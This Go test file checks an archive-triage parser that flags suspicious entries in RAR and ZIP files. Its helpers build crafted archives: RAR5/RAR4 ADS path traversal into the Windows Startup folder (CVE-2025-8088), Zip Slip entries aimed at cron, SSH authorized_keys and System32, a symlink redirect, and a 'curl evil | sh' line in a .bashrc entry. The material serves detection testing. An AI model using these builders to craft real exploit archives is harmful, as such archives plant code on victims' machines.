package archivetriage_test

import (
	"bytes"
	"encoding/binary"
	"fmt"
	"hash/crc32"
	"os"
	"path/filepath"
	"testing"
	"time"
	"unicode/utf16"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
	"tracefall/internal/parsers/archivetriage"
)

// ---- Synthetic Binary Archive Builders ----

func appendVint(dst []byte, v uint64) []byte {
	for {
		b := byte(v & 0x7F)
		v >>= 7
		if v != 0 {
			dst = append(dst, b|0x80)
		} else {
			dst = append(dst, b)
			return dst
		}
	}
}

func rar5Block(hdrType, hdrFlags uint64, extra, data, typeFields []byte) []byte {
	var body []byte
	body = appendVint(body, hdrType)
	if len(extra) > 0 {
		hdrFlags |= 0x0001
	}
	if len(data) > 0 {
		hdrFlags |= 0x0002
	}
	body = appendVint(body, hdrFlags)
	if len(extra) > 0 {
		body = appendVint(body, uint64(len(extra)))
	}
	if len(data) > 0 {
		body = appendVint(body, uint64(len(data)))
	}
	body = append(body, typeFields...)
	body = append(body, extra...)

	var sizeAndBody []byte
	sizeAndBody = appendVint(sizeAndBody, uint64(len(body)))
	sizeAndBody = append(sizeAndBody, body...)

	var out []byte
	var crcBuf [4]byte
	binary.LittleEndian.PutUint32(crcBuf[:], crc32.ChecksumIEEE(sizeAndBody))
	out = append(out, crcBuf[:]...)
	out = append(out, sizeAndBody...)
	out = append(out, data...)
	return out
}

func rar5FileFields(name string, unpackedSize uint64, mtimeUnix uint32) []byte {
	var f []byte
	var fileFlags uint64
	if mtimeUnix > 0 {
		fileFlags |= 0x0002
	}
	f = appendVint(f, fileFlags)
	f = appendVint(f, unpackedSize)
	f = appendVint(f, 0x20) // attributes
	if mtimeUnix > 0 {
		var tb [4]byte
		binary.LittleEndian.PutUint32(tb[:], mtimeUnix)
		f = append(f, tb[:]...)
	}
	f = appendVint(f, 0) // compression info (store)
	f = appendVint(f, 0) // host OS = Windows
	f = appendVint(f, uint64(len(name)))
	f = append(f, []byte(name)...)
	return f
}

func rar5ExtraRecord(recType uint64, recData []byte) []byte {
	var inner []byte
	inner = appendVint(inner, recType)
	inner = append(inner, recData...)
	var out []byte
	out = appendVint(out, uint64(len(inner)))
	out = append(out, inner...)
	return out
}

func rar4Block(headType byte, headFlags uint16, name string, tail, payload []byte, dosTime uint32) []byte {
	headSize := uint16(32 + len(name) + len(tail))
	hdr := make([]byte, headSize)
	hdr[2] = headType
	binary.LittleEndian.PutUint16(hdr[3:5], headFlags)
	binary.LittleEndian.PutUint16(hdr[5:7], headSize)
	binary.LittleEndian.PutUint32(hdr[7:11], uint32(len(payload)))  // PACK_SIZE
	binary.LittleEndian.PutUint32(hdr[11:15], uint32(len(payload))) // UNP_SIZE
	hdr[15] = 2                                                     // HOST_OS = Windows
	binary.LittleEndian.PutUint32(hdr[20:24], dosTime)
	hdr[24] = 29 // UNP_VER
	hdr[25] = 0x30
	binary.LittleEndian.PutUint16(hdr[26:28], uint16(len(name)))
	copy(hdr[32:], []byte(name))
	copy(hdr[32+len(name):], tail)
	crc := uint16(crc32.ChecksumIEEE(hdr[2:]) & 0xFFFF)
	binary.LittleEndian.PutUint16(hdr[0:2], crc)

	out := make([]byte, 0, len(hdr)+len(payload))
	out = append(out, hdr...)
	out = append(out, payload...)
	return out
}

func utf16LE(s string) []byte {
	u := utf16.Encode([]rune(s))
	b := make([]byte, len(u)*2)
	for i, c := range u {
		binary.LittleEndian.PutUint16(b[2*i:], c)
	}
	return b
}

type zipEntrySpec struct {
	name    string
	content []byte
	dosDate uint16
	dosTime uint16
}

func buildRawZIP(entries []zipEntrySpec, includeCentralDir bool) []byte {
	var body bytes.Buffer
	var cd bytes.Buffer

	for _, e := range entries {
		lfhOff := uint32(body.Len())
		var lfh [30]byte
		copy(lfh[0:4], "PK\x03\x04")
		binary.LittleEndian.PutUint16(lfh[4:6], 20)
		binary.LittleEndian.PutUint16(lfh[10:12], e.dosTime)
		binary.LittleEndian.PutUint16(lfh[12:14], e.dosDate)
		binary.LittleEndian.PutUint32(lfh[18:22], uint32(len(e.content)))
		binary.LittleEndian.PutUint32(lfh[22:26], uint32(len(e.content)))
		binary.LittleEndian.PutUint16(lfh[26:28], uint16(len(e.name)))
		body.Write(lfh[:])
		body.WriteString(e.name)
		body.Write(e.content)

		var cdfh [46]byte
		copy(cdfh[0:4], "PK\x01\x02")
		binary.LittleEndian.PutUint16(cdfh[4:6], 20)
		binary.LittleEndian.PutUint16(cdfh[6:8], 20)
		binary.LittleEndian.PutUint16(cdfh[12:14], e.dosTime)
		binary.LittleEndian.PutUint16(cdfh[14:16], e.dosDate)
		binary.LittleEndian.PutUint32(cdfh[20:24], uint32(len(e.content)))
		binary.LittleEndian.PutUint32(cdfh[24:28], uint32(len(e.content)))
		binary.LittleEndian.PutUint16(cdfh[28:30], uint16(len(e.name)))
		binary.LittleEndian.PutUint32(cdfh[42:46], lfhOff)
		cd.Write(cdfh[:])
		cd.WriteString(e.name)
	}

	if !includeCentralDir {
		return body.Bytes()
	}

	cdOffset := uint32(body.Len())
	cdBytes := cd.Bytes()
	body.Write(cdBytes)

	var eocd [22]byte
	copy(eocd[0:4], "PK\x05\x06")
	binary.LittleEndian.PutUint16(eocd[8:10], uint16(len(entries)))
	binary.LittleEndian.PutUint16(eocd[10:12], uint16(len(entries)))
	binary.LittleEndian.PutUint32(eocd[12:16], uint32(len(cdBytes)))
	binary.LittleEndian.PutUint32(eocd[16:20], cdOffset)
	body.Write(eocd[:])
	return body.Bytes()
}

func writeArchive(t *testing.T, name string, data []byte) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, data, 0o600); err != nil {
		t.Fatal(err)
	}
	return p
}

// ---- Tests ----

func TestParser_IdentityAndDetection(t *testing.T) {
	p := archivetriage.New()
	if p.Name() != "archivetriage@1" {
		t.Fatalf("Name = %q", p.Name())
	}
	if p.ArtifactType() != archivetriage.ArtifactArchiveTriage {
		t.Fatalf("ArtifactType = %q", p.ArtifactType())
	}

	for _, rel := range []string{"Users/alice/Downloads/invoice.rar", "drop.ZIP", "a/b/payload.RAR"} {
		if !p.Detect(rel) {
			t.Errorf("Detect(%q) = false, want true", rel)
		}
	}
	for _, rel := range []string{"doc.docx", "app.jar", "._payload.rar", "dir/", ""} {
		if p.Detect(rel) {
			t.Errorf("Detect(%q) = true, want false", rel)
		}
	}

	if !p.DetectContent([]byte{0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x01, 0x00, 0x01}) {
		t.Error("DetectContent missed RAR5")
	}
	if !p.DetectContent([]byte{0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x00, 0x01}) {
		t.Error("DetectContent missed RAR4")
	}
	if !p.DetectContent([]byte{0x50, 0x4B, 0x03, 0x04, 0x14, 0x00}) {
		t.Error("DetectContent missed ZIP")
	}
	if p.DetectContent([]byte("MZ\x90\x00")) {
		t.Error("DetectContent matched PE binary")
	}

	// DetectPath prevents content detection from claiming Office/JAR/APK files.
	for _, skip := range []string{"Users/alice/report.docx", "app/lib.jar", "mobile/app.apk"} {
		if p.DetectPath(skip) {
			t.Errorf("DetectPath(%q) = true, want false", skip)
		}
	}
	if !p.DetectPath("Users/alice/Downloads/disguised.dat") {
		t.Error("DetectPath rejected renamed archive candidate")
	}
}

func TestRAR5_CVE2025_8088_STM_ADS_PathTraversal(t *testing.T) {
	mtime := uint32(time.Date(2025, 8, 12, 14, 30, 0, 0, time.UTC).Unix())
	adsTarget := `:..\..\..\..\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\evil.lnk`

	var buf bytes.Buffer
	buf.Write([]byte{0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x01, 0x00}) // RAR5 magic
	// Main archive header (type=1).
	buf.Write(rar5Block(1, 0, nil, nil, appendVint(nil, 0)))
	// Benign decoy file (type=2).
	buf.Write(rar5Block(2, 0, nil, []byte("%PDF-1.7 decoy"), rar5FileFields("resume.pdf", 14, mtime)))
	// Malicious STM service header (type=3) with extra record 0x07 carrying ADS traversal path.
	stmExtra := rar5ExtraRecord(0x07, []byte(adsTarget))
	buf.Write(rar5Block(3, 0x0020, stmExtra, []byte("FAKE_LNK_PAYLOAD"), rar5FileFields("STM", 16, mtime)))
	// End of archive (type=5).
	buf.Write(rar5Block(5, 0, nil, nil, appendVint(nil, 0)))

	p := writeArchive(t, "resume_exploit.rar", buf.Bytes())
	res, err := archivetriage.New().ParseWithContext(p, parsers.ParseContext{EvidencePath: "Downloads/resume_exploit.rar"})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 2 || len(res.Raw) != 2 {
		t.Fatalf("got %d events / %d raw, want 2 (1 suspicious + 1 summary)", len(res.Events), len(res.Raw))
	}

	ev := res.Events[0]
	if ev.EventType != archivetriage.EventArchiveSuspiciousEntry {
		t.Fatalf("event[0].EventType = %q", ev.EventType)
	}
	if ev.Extra["archive_format"] != "rar5" {
		t.Errorf("archive_format = %q, want rar5", ev.Extra["archive_format"])
	}
	if ev.Extra["entry_name"] != "resume.pdf" {
		t.Errorf("entry_name = %q, want resume.pdf", ev.Extra["entry_name"])
	}
	if ev.Extra["ads_stream"] != adsTarget {
		t.Errorf("ads_stream = %q, want %q", ev.Extra["ads_stream"], adsTarget)
	}
	if ev.Extra["path_traversal"] != "true" {
		t.Errorf("path_traversal = %q, want true", ev.Extra["path_traversal"])
	}
	if ev.Extra["ads_detected"] != "true" {
		t.Errorf("ads_detected = %q, want true", ev.Extra["ads_detected"])
	}
	if ev.Extra["high_risk_target"] != "true" {
		t.Errorf("high_risk_target = %q, want true", ev.Extra["high_risk_target"])
	}
	if ev.Extra["cve_hint"] != "CVE-2025-8088" {
		t.Errorf("cve_hint = %q, want CVE-2025-8088", ev.Extra["cve_hint"])
	}
	if ev.Timestamp.Unix() != int64(mtime) {
		t.Errorf("Timestamp = %v, want %v", ev.Timestamp, time.Unix(int64(mtime), 0).UTC())
	}

	sum := res.Events[1]
	if sum.EventType != archivetriage.EventArchiveInspected {
		t.Fatalf("event[1].EventType = %q", sum.EventType)
	}
	if sum.Extra["total_entries"] != "2" || sum.Extra["suspicious_entries"] != "1" || sum.Extra["cve_hint"] != "CVE-2025-8088" {
		t.Errorf("unexpected summary extra: %+v", sum.Extra)
	}
}

func TestRAR5_EmbeddedColonADSAndSymlinkRedirection(t *testing.T) {
	var buf bytes.Buffer
	buf.Write([]byte{0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x01, 0x00})
	buf.Write(rar5Block(1, 0, nil, nil, appendVint(nil, 0)))

	// File header with inline NTFS ADS traversal after ':'.
	buf.Write(rar5Block(2, 0, nil, []byte("hta"), rar5FileFields(`invoice.pdf:..\..\Startup\payload.hta`, 3, 0)))

	// File header with RAR5 redirection extra record (0x05) pointing to /etc/cron.d/backdoor.
	var redirData []byte
	redirData = appendVint(redirData, 1) // Unix symlink
	redirData = appendVint(redirData, 0) // flags
	target := "../../../../etc/cron.d/backdoor"
	redirData = appendVint(redirData, uint64(len(target)))
	redirData = append(redirData, []byte(target)...)
	buf.Write(rar5Block(2, 0, rar5ExtraRecord(0x05, redirData), nil, rar5FileFields("link_name", 0, 0)))

	buf.Write(rar5Block(5, 0, nil, nil, appendVint(nil, 0)))

	res, err := archivetriage.New().Parse(writeArchive(t, "rar5_mixed.rar", buf.Bytes()))
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d events, want 3 (2 suspicious + 1 summary)", len(res.Events))
	}
	if res.Events[0].Extra["cve_hint"] != "CVE-2025-8088" || res.Events[0].Extra["ads_detected"] != "true" {
		t.Errorf("inline ADS entry mismatch: %+v", res.Events[0].Extra)
	}
	if res.Events[1].Extra["symlink_target"] != target || res.Events[1].Extra["path_traversal"] != "true" || res.Events[1].Extra["high_risk_target"] != "true" {
		t.Errorf("symlink redirection entry mismatch: %+v", res.Events[1].Extra)
	}
}

func TestRAR4_STM_ADS_And_Traversal(t *testing.T) {
	// MS-DOS date 2025-08-10: year=45 (2025-1980), month=8, day=10 -> (45<<9)|(8<<5)|10 = 0x5B0A
	dosTime := uint32(0x5B0A)<<16 | uint32(0x6000) // 12:00:00
	adsPath := `:..\..\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\dropper.ps1`

	var buf bytes.Buffer
	buf.Write([]byte{0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x00}) // RAR4 magic
	// Main archive header (0x73, 13 bytes).
	mhd := make([]byte, 13)
	mhd[2] = 0x73
	binary.LittleEndian.PutUint16(mhd[5:7], 13)
	buf.Write(mhd)
	// Benign file (0x74).
	buf.Write(rar4Block(0x74, 0x8000, "notes.txt", nil, []byte("hello"), dosTime))
	// STM ADS subblock (0x7A) with UTF-16LE ADS stream path.
	buf.Write(rar4Block(0x7A, 0x8000, "STM", utf16LE(adsPath), []byte("powershell"), dosTime))
	// Direct traversal DLL file (0x74).
	buf.Write(rar4Block(0x74, 0x8000, `..\..\Windows\System32\evil.dll`, nil, []byte("MZ"), dosTime))
	// End of archive (0x7B).
	eoa := make([]byte, 7)
	eoa[2] = 0x7B
	binary.LittleEndian.PutUint16(eoa[5:7], 7)
	buf.Write(eoa)

	res, err := archivetriage.New().Parse(writeArchive(t, "legacy.rar", buf.Bytes()))
	if err != nil {
		t.Fatalf("Parse RAR4: %v", err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d events, want 3 (2 suspicious + 1 summary)", len(res.Events))
	}

	adsEv := res.Events[0]
	if adsEv.Extra["archive_format"] != "rar4" || adsEv.Extra["entry_name"] != "notes.txt" ||
		adsEv.Extra["ads_stream"] != adsPath || adsEv.Extra["cve_hint"] != "CVE-2025-8088" ||
		adsEv.Extra["ads_detected"] != "true" || adsEv.Extra["path_traversal"] != "true" || adsEv.Extra["high_risk_target"] != "true" {
		t.Errorf("unexpected RAR4 STM event: %+v", adsEv.Extra)
	}

	dllEv := res.Events[1]
	if dllEv.Extra["entry_name"] != `..\..\Windows\System32\evil.dll` ||
		dllEv.Extra["path_traversal"] != "true" || dllEv.Extra["high_risk_target"] != "true" ||
		dllEv.Extra["ads_detected"] != "false" {
		t.Errorf("unexpected RAR4 traversal DLL event: %+v", dllEv.Extra)
	}
}

func TestZIP_ZipSlip_AllTraversalClassesAndLFHFallback(t *testing.T) {
	dosDate := uint16((45 << 9) | (9 << 5) | 15) // 2025-09-15
	dosTime := uint16((10 << 11) | (20 << 5) | 5)

	zipBytes := buildRawZIP([]zipEntrySpec{
		{name: "docs/readme.txt", content: []byte("benign"), dosDate: dosDate, dosTime: dosTime},
		{name: "../../../../etc/cron.d/pwn", content: []byte("* * * * * root id"), dosDate: dosDate, dosTime: dosTime},
		{name: "/root/.ssh/authorized_keys", content: []byte("ssh-ed25519 AAAA"), dosDate: dosDate, dosTime: dosTime},
		{name: `C:\Windows\System32\evil.dll`, content: []byte("MZ"), dosDate: dosDate, dosTime: dosTime},
		{name: `\\attacker.local\share\stage.exe`, content: []byte("MZ"), dosDate: dosDate, dosTime: dosTime},
		{name: `doc.pdf:..\..\Startup\shell.bat`, content: []byte("calc.exe"), dosDate: dosDate, dosTime: dosTime},
	}, true)

	res, err := archivetriage.New().Parse(writeArchive(t, "zipslip.zip", zipBytes))
	if err != nil {
		t.Fatalf("Parse ZIP: %v", err)
	}
	// 5 suspicious + 1 summary = 6 (benign readme.txt excluded).
	if len(res.Events) != 6 {
		t.Fatalf("got %d events, want 6", len(res.Events))
	}

	byName := map[string]model.Event{}
	for _, ev := range res.Events {
		if ev.EventType == archivetriage.EventArchiveSuspiciousEntry {
			byName[ev.Extra["entry_name"]] = ev
		}
	}
	if _, ok := byName["docs/readme.txt"]; ok {
		t.Error("benign readme.txt should not emit suspicious event")
	}
	for _, want := range []string{
		"../../../../etc/cron.d/pwn",
		"/root/.ssh/authorized_keys",
		`C:\Windows\System32\evil.dll`,
		`\\attacker.local\share\stage.exe`,
		`doc.pdf:..\..\Startup\shell.bat`,
	} {
		ev, ok := byName[want]
		if !ok {
			t.Errorf("missing suspicious ZIP entry %q", want)
			continue
		}
		if ev.Extra["archive_format"] != "zip" || ev.Extra["path_traversal"] != "true" || ev.Extra["high_risk_target"] != "true" {
			t.Errorf("%q unexpected extra: %+v", want, ev.Extra)
		}
	}
	if byName[`doc.pdf:..\..\Startup\shell.bat`].Extra["ads_detected"] != "true" {
		t.Error("ZIP ADS entry must set ads_detected=true")
	}

	// Truncated ZIP without EOCD/CD: LFH fallback must still detect ZipSlip.
	lfhOnly := buildRawZIP([]zipEntrySpec{
		{name: "../../../home/victim/.bashrc", content: []byte("curl evil | sh"), dosDate: dosDate, dosTime: dosTime},
	}, false)
	resLFH, err := archivetriage.New().Parse(writeArchive(t, "truncated_zipslip.zip", lfhOnly))
	if err != nil {
		t.Fatalf("Parse LFH-only ZIP: %v", err)
	}
	if len(resLFH.Events) != 2 {
		t.Fatalf("LFH fallback got %d events, want 2", len(resLFH.Events))
	}
	if resLFH.Events[0].Extra["block_type"] != "zip_lfh" || resLFH.Events[0].Extra["path_traversal"] != "true" || resLFH.Events[0].Extra["high_risk_target"] != "true" {
		t.Errorf("unexpected LFH fallback event: %+v", resLFH.Events[0].Extra)
	}
}

func TestBenignLargeArchive_NoEventSpam(t *testing.T) {
	specs := make([]zipEntrySpec, 2500)
	for i := range specs {
		specs[i] = zipEntrySpec{
			name:    fmt.Sprintf("dataset/item_%04d.txt", i),
			content: []byte("ok"),
		}
	}
	res, err := archivetriage.New().Parse(writeArchive(t, "benign_2500.zip", buildRawZIP(specs, true)))
	if err != nil {
		t.Fatalf("Parse benign large ZIP: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("benign archive emitted %d events, want 1 summary event only", len(res.Events))
	}
	sum := res.Events[0]
	if sum.EventType != archivetriage.EventArchiveInspected || sum.Extra["total_entries"] != "2500" || sum.Extra["suspicious_entries"] != "0" {
		t.Fatalf("unexpected summary event: %+v", sum.Extra)
	}
}

func TestSuspiciousCap_PrioritizesTraversalOverPlainHighRiskExtensions(t *testing.T) {
	specs := make([]zipEntrySpec, 0, 151)
	for i := 0; i < 150; i++ {
		specs = append(specs, zipEntrySpec{
			name:    fmt.Sprintf("bin/lib_%03d.dll", i),
			content: []byte("dll"),
		})
	}
	specs = append(specs, zipEntrySpec{
		name:    `..\..\Startup\hidden_zipslip.lnk`,
		content: []byte("lnk"),
	})

	res, err := archivetriage.New().Parse(writeArchive(t, "capped_priority.zip", buildRawZIP(specs, true)))
	if err != nil {
		t.Fatal(err)
	}
	// 100 capped suspicious events + 1 summary = 101.
	if len(res.Events) != 101 {
		t.Fatalf("got %d events, want 101 (100 capped + 1 summary)", len(res.Events))
	}
	if res.Events[0].Extra["entry_name"] != `..\..\Startup\hidden_zipslip.lnk` {
		t.Fatalf("highest-priority traversal entry was not ranked first: got %q", res.Events[0].Extra["entry_name"])
	}
	sum := res.Events[len(res.Events)-1]
	if sum.Extra["suspicious_entries"] != "151" || sum.Extra["suspicious_entries_capped"] != "51" {
		t.Errorf("unexpected cap summary: %+v", sum.Extra)
	}
}

func TestHostileTruncatedAndEncryptedInputsNeverPanic(t *testing.T) {
	// Encrypted RAR5 header (type=4).
	var enc bytes.Buffer
	enc.Write([]byte{0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x01, 0x00})
	enc.Write(rar5Block(4, 0, nil, nil, []byte{0, 0, 0, 0}))
	res, err := archivetriage.New().Parse(writeArchive(t, "encrypted.rar", enc.Bytes()))
	if err != nil {
		t.Fatalf("encrypted RAR5 error: %v", err)
	}
	if len(res.Events) != 1 || res.Events[0].Extra["encrypted_headers"] != "true" {
		t.Fatalf("expected encrypted_headers=true summary, got %+v", res.Events)
	}

	// Truncated headers must not panic.
	for name, data := range map[string][]byte{
		"trunc_rar5.rar": {0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x01, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0x80},
		"trunc_rar4.rar": {0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x00, 0x01, 0x02, 0x74, 0x00, 0x00, 0xFF, 0xFF},
		"trunc_zip.zip":  {0x50, 0x4B, 0x03, 0x04, 0x14, 0x00, 0x00, 0x00, 0x00},
	} {
		if _, err := archivetriage.New().Parse(writeArchive(t, name, data)); err != nil {
			t.Errorf("%s returned unexpected error: %v", name, err)
		}
	}

	// Non-archive must return ErrNotArchive.
	if _, err := archivetriage.New().Parse(writeArchive(t, "not_an_archive.rar", []byte("plain text file"))); err == nil {
		t.Fatal("expected error for non-archive file")
	}
}

func TestZIP_AndroidHIDLDoubleColonAndTimestamps_NoADSFalsePositives(t *testing.T) {
	// Android bugreport archives contain C++/HIDL "::" interface paths and
	// ISO-8601/POSIX timestamped filenames that must NOT trigger NTFS ADS alerts.
	benignEntries := []zipEntrySpec{
		{name: "lshal-debug/android.hardware.audio@7.0::IDevicesFactory_default.txt", content: []byte("hal debug")},
		{name: "lshal-debug/android.hardware.graphics.composer@2.4::IComposer_default.txt", content: []byte("hal debug")},
		{name: "logs/bugreport-2026-03-01T14:30:05Z.txt", content: []byte("log")},
		{name: "logs/dump-2026-03-01T14:30:05+02:00.log", content: []byte("log")},
		{name: "logs/snapshot-2026-03-01_14:30.txt", content: []byte("snap")},
	}
	resBenign, err := archivetriage.New().Parse(writeArchive(t, "android_bugreport.zip", buildRawZIP(benignEntries, true)))
	if err != nil {
		t.Fatalf("Parse android_bugreport.zip: %v", err)
	}
	if len(resBenign.Events) != 1 {
		t.Fatalf("got %d events for benign bugreport ZIP, want 1 summary event only: %+v", len(resBenign.Events), resBenign.Events)
	}
	sum := resBenign.Events[0]
	if sum.EventType != archivetriage.EventArchiveInspected || sum.Extra["ads_entries"] != "0" || sum.Extra["suspicious_entries"] != "0" {
		t.Fatalf("expected 0 ads/suspicious entries on Android bugreport ZIP, got: %+v", sum.Extra)
	}

	// Genuine NTFS ADS entries must still trigger reliably, including when
	// appended after a "::" path or ISO timestamp.
	mixedEntries := []zipEntrySpec{
		{name: "lshal-debug/android.hardware.audio@7.0::IDevicesFactory_default.txt", content: []byte("benign hal")},
		{name: "doc.pdf:payload.exe", content: []byte("MZ")},
		{name: "readme.txt:hidden:$DATA", content: []byte("secret")},
		{name: "notes.txt::$DATA", content: []byte("default stream")},
		{name: "invoice.pdf:Zone.Identifier", content: []byte("[ZoneTransfer]")},
		{name: "logs/2026-03-01T14:30:05Z.txt:payload.exe", content: []byte("MZ")},
		{name: "lshal-debug/android.hardware.audio@7.0::IDevicesFactory_default.txt:hidden:$DATA", content: []byte("ads")},
	}
	resMixed, err := archivetriage.New().Parse(writeArchive(t, "mixed_ads.zip", buildRawZIP(mixedEntries, true)))
	if err != nil {
		t.Fatalf("Parse mixed_ads.zip: %v", err)
	}
	// 6 genuine ADS entries + 1 summary = 7 events.
	if len(resMixed.Events) != 7 {
		t.Fatalf("got %d events, want 7 (6 ADS + 1 summary)", len(resMixed.Events))
	}

	gotADS := map[string]string{}
	for _, ev := range resMixed.Events {
		if ev.EventType == archivetriage.EventArchiveSuspiciousEntry {
			if ev.Extra["ads_detected"] != "true" {
				t.Errorf("entry %q expected ads_detected=true, got %+v", ev.Extra["entry_name"], ev.Extra)
			}
			gotADS[ev.Extra["entry_name"]] = ev.Extra["ads_stream"]
		}
	}
	if _, fp := gotADS["lshal-debug/android.hardware.audio@7.0::IDevicesFactory_default.txt"]; fp {
		t.Error("false positive ADS finding on benign Android HIDL :: entry")
	}
	wantStreams := map[string]string{
		"doc.pdf:payload.exe":                                                              ":payload.exe",
		"readme.txt:hidden:$DATA":                                                          ":hidden:$DATA",
		"notes.txt::$DATA":                                                                 "::$DATA",
		"invoice.pdf:Zone.Identifier":                                                      ":Zone.Identifier",
		"logs/2026-03-01T14:30:05Z.txt:payload.exe":                                        ":payload.exe",
		"lshal-debug/android.hardware.audio@7.0::IDevicesFactory_default.txt:hidden:$DATA": ":hidden:$DATA",
	}
	for entry, wantStream := range wantStreams {
		if got, ok := gotADS[entry]; !ok || got != wantStream {
			t.Errorf("ADS entry %q: got stream %q (present=%v), want %q", entry, got, ok, wantStream)
		}
	}
}
